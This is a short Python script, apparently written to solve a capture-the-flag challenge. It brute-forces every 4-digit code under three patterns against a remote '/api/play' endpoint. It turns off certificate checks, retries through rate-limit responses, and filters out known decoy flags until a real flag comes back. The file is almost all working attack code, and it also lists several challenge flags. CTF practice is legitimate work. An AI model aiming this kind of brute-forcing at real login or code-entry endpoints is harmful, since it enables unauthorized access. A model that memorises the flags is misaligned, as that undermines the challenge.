import requests, urllib3, time, sys
urllib3.disable_warnings()
BASE="https://dead-air-1380c88a7cf6.136-85-90-197.sslip.io"
DECOYS={"AICA{f4c70ry_d3f4ul75_0p3n_0nly_7h3_b4773ry_c0v3r}",
        "AICA{bl00p3r_r33l_574rr1ng_y0u_4nd_4_d3bu6_h34d3r}",
        "AICA{7h15_15_0nly_4_7357_c4rd_pl3453_574nd_by}"}
s=requests.Session(); s.verify=False
def play(code):
    for attempt in range(12):
        try:
            r=s.post(BASE+"/api/play", json={"code":code}, timeout=10)
        except Exception:
            time.sleep(0.2); continue
        if r.status_code==429:
            time.sleep(0.25); continue
        if r.status_code!=200:
            time.sleep(0.1); continue
        try: return r.json()
        except Exception:
            time.sleep(0.1); continue
    return None

def scan(pattern, width, lo, hi):
    print(f"[brute] pattern={pattern!r} {lo}..{hi} start", flush=True)
    t0=time.time()
    for i in range(lo,hi+1):
        code=pattern.format(str(i).zfill(width))
        j=play(code)
        if j and j.get("signal") and j.get("tape") not in DECOYS:
            print(f"[+] HIT code={code!r} -> {j}", flush=True)
            print(f"[+] FLAG: {j.get('tape')}", flush=True)
            return code,j
        if i % 500 == 0:
            el=time.time()-t0
            print(f"  {code}  {i-lo+1} done {el:.0f}s {(i-lo+1)/max(el,1):.1f}/s", flush=True)
    print(f"[brute] pattern={pattern!r} finished no hit", flush=True)
    return None

if __name__=="__main__":
    plans=[("CH3-{}-RESET",4,0,9999),("CH3-{}",4,0,9999),("{}",4,0,9999)]
    # allow selection via argv
    if len(sys.argv)>1:
        idx=int(sys.argv[1]); plans=[plans[idx]]
    for pat,w,lo,hi in plans:
        r=scan(pat,w,lo,hi)
        if r: break
